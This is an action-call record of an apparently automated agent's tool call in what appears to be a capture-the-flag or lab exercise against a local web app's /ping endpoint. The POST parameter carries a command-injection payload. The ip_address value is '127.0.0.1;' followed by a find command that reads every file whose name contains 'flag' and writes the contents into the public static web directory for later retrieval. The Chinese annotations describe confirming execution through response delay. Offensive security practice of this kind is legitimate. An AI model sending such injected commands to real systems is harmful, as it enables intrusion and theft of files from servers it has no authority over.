# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若响应延迟\u003e3s说明命令执行成功，后续GET读取验证","directly_call_identifier":"find_and_write_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"ip_address=127.0.0.1;find / -name '*flag*' -exec cat {} \\; 2\u003e/dev/null \u003e /app/static/f.txt","show-request":"yes","timeout":20,"url":"http://127.0.0.1:32800/ping"},"next_movements":[{"id":"try_common_flag_paths","op":"done"},{"content":"使用find递归搜索含flag关键字的文件并写入web目录","id":"find_flag_recursive","op":"add"}]}
```

